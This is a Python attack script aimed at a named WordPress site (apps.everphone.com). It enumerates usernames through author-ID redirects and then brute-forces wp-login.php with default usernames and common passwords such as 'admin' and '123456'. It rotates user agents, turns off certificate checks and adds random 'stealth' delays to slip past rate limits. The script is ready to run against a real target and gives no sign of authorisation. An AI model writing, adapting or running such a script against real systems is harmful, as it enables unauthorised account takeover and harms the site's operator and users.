import requests
import concurrent.futures
import time
import random
from colorama import Fore, Style, init
from urllib3.exceptions import InsecureRequestWarning

# --- SETUP ---
init(autoreset=True)
requests.packages.urllib3.disable_warnings(category=InsecureRequestWarning)

TARGET = "https://apps.everphone.com"
LOGIN_URL = f"{TARGET}/wp-login.php"

# Agar user enumeration fail ho jaye, to in usernames ko try karo
FALLBACK_USERS = ["admin", "administrator", "manager", "everphone", "user"]

# Common Passwords list
PASSWORDS = ["password", "admin", "123456", "Welcome1", "everphone", "pass123"]

USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/92.0.4515.107 Safari/537.36"
]

def get_headers():
    return {"User-Agent": random.choice(USER_AGENTS)}

# --- STEP 1: FIND REAL USERS ---
def hunt_users():
    print(Fore.CYAN + "[*] Phase 1: Hunting for Valid Usernames...")
    found_users = []
    
    # Check ID 1 to 5
    for i in range(1, 6):
        try:
            url = f"{TARGET}/?author={i}"
            resp = requests.get(url, headers=get_headers(), verify=False, timeout=5, allow_redirects=False)
            
            if resp.status_code in [301, 302]:
                loc = resp.headers.get('Location', '')
                if "/author/" in loc:
                    user = loc.split("/author/")[-1].strip("/")
                    print(Fore.GREEN + Style.BRIGHT + f"[+] Found User (ID {i}): {user}")
                    found_users.append(user)
        except:
            pass
            
    if not found_users:
        print(Fore.YELLOW + "[-] No users found via enumeration. Using fallback list.")
        return FALLBACK_USERS
    
    return found_users

# --- STEP 2: BYPASS COOKIE & ATTACK ---
def smart_login(username, password):
    # Session object cookies ko automatically sambhal lega
    session = requests.Session()
    
    try:
        # 1. GET Request (Cookie Set Karne Ke Liye)
        session.get(LOGIN_URL, headers=get_headers(), verify=False, timeout=10)
        
        # 2. POST Request (Login Attempt)
        payload = {
            'log': username,
            'pwd': password,
            'wp-submit': 'Log In',
            'redirect_to': f'{TARGET}/wp-admin/',
            'testcookie': '1'
        }
        
        resp = session.post(LOGIN_URL, data=payload, headers=get_headers(), verify=False, timeout=10)
        
        # 3. Analyze Response
        if "dashboard" in resp.url or "wp-admin" in resp.url or "Log Out" in resp.text:
            return True, "SUCCESS"
        
        elif "Cookies are blocked" in resp.text:
            return False, "COOKIE_ERROR (Script needs adjustment)"
            
        elif "password you entered for the username" in resp.text or "incorrect_password" in resp.text:
            return False, "WRONG_PASSWORD"
            
        elif "Invalid username" in resp.text or "Unknown username" in resp.text:
            return False, "INVALID_USER"
            
        else:
            return False, "UNKNOWN"

    except Exception as e:
        return False, str(e)

# --- MAIN EXECUTION ---
def start_engine():
    print(Fore.CYAN + Style.BRIGHT + f"""
    =======================================================
       WP SMART AUTH (Cookie Bypass & Enumeration)
       Target: {TARGET}
    =======================================================
    """)
    
    # Phase 1: Hunt
    targets = hunt_users()
    print(Fore.WHITE + f"[*] Targeting Users: {', '.join(targets)}")
    print(Fore.YELLOW + "-------------------------------------------------------")
    
    # Phase 2: Attack
    print(Fore.CYAN + "[*] Phase 2: Brute-Forcing with Smart Cookies...")
    
    for user in targets:
        for pwd in PASSWORDS:
            print(Fore.MAGENTA + f"[*] Trying: {user}:{pwd} ...", end="\r")
            
            success, status = smart_login(user, pwd)
            
            if success:
                print(Fore.GREEN + Style.BRIGHT + f"\n[!!!] ACCESS GRANTED: {user} : {pwd}")
                return # Stop scan on success
            
            elif status == "COOKIE_ERROR":
                print(Fore.RED + f"\n[!] Failed to bypass cookies. Server is very strict.")
                return
            
            elif status == "INVALID_USER":
                print(Fore.RED + f"\n[-] Username '{user}' does not exist. Skipping.")
                break # Stop trying passwords for this user
                
            # Stealth Delay
            time.sleep(random.uniform(0.5, 1.5))

    print(Fore.CYAN + "\n[*] Scan Complete.")

if __name__ == "__main__":
    start_engine()
